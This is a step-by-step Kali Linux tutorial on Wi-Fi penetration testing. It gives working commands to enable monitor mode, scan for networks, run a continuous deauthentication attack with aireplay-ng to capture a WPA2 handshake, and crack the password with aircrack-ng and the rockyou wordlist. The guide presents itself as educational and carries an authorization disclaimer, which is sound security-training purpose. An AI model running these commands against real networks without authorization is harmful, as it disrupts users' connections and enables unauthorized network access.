# Wi-Fi Penetration Testing with Kali Linux

## Overview
This guide demonstrates Wi-Fi penetration testing techniques using Kali Linux tools for educational purposes. The process involves capturing WPA2 handshakes and attempting password recovery.

## Prerequisites
- Kali Linux VM
- Wireless network adapter supporting monitor mode
- Target network for testing (with proper authorization)

## Step 1: Verify Network Interfaces

### Check Available Wireless Adapters
```bash
iwconfig
```
- Identifies wireless network adapters (typically `wlan0`)

### Check Adapter Capabilities
```bash
iw list <wireless_adapter>
```
- Verify support for both "managed" and "monitor" modes

## Step 2: Enable Monitor Mode

### Kill Conflicting Processes
```bash
sudo airmon-ng check kill
```

### Start Monitor Mode
```bash
sudo airmon-ng start wlan0
```

### Verify Monitor Mode
```bash
iwconfig
sudo airmon-ng
```
- Interface should show "monitor" mode
- New interface `wlan0mon` should appear

## Step 3: Network Discovery

### Scan for Target Networks
```bash
sudo airodump-ng wlan0mon
```

### Record Target Information
- **ESSID**: Network name
- **BSSID**: MAC address
- **Channel**: Channel number

## Step 4: Capture 4-Way Handshake

### Terminal 1 - Capture Traffic
```bash
sudo airodump-ng -w <output_file> -c <channel> -d <BSSID> wlan0mon
```

### Terminal 2 - Deauthentication Attack
```bash
sudo aireplay-ng --deauth 0 -a <Target_MAC> wlan0mon
```

### Success Indicator
- Look for "WPA Handshake" message in airodump-ng window
- Stop both processes with `Ctrl+C`

## Step 5: Return to Managed Mode

### Stop Monitor Mode
```bash
sudo airmon-ng stop wlan0mon
```

### Verify Managed Mode
```bash
iwconfig
```

## Step 6: Password Cracking

### Extract Wordlist (if needed)
```bash
sudo gzip -d /usr/share/wordlists/rockyou.txt.gz
```

### Crack Password
```bash
sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt <capture_file>.cap
```

## Tools Used
- **iwconfig**: Display/configure wireless network interfaces
- **iw**: Show wireless device capabilities
- **airmon-ng**: Enable/disable monitor mode
- **airodump-ng**: Capture wireless traffic
- **aireplay-ng**: Perform deauthentication attacks
- **aircrack-ng**: Crack WPA/WPA2 passwords

## Important Notes
⚠️ **Legal Disclaimer**: Only perform these techniques on networks you own or have explicit permission to test. Unauthorized access to wireless networks is illegal.

## Command Reference
| Command | Purpose |
|---------|---------|
| `iwconfig` | View wireless interfaces |
| `iw list wlan0` | Check adapter capabilities |
| `sudo airmon-ng check kill` | Kill conflicting processes |
| `sudo airmon-ng start wlan0` | Enable monitor mode |
| `sudo airodump-ng wlan0mon` | Scan for networks |
| `sudo aireplay-ng --deauth 0 -a <MAC> wlan0mon` | Deauth attack |
| `sudo aircrack-ng -w wordlist.txt capture.cap` | Crack password |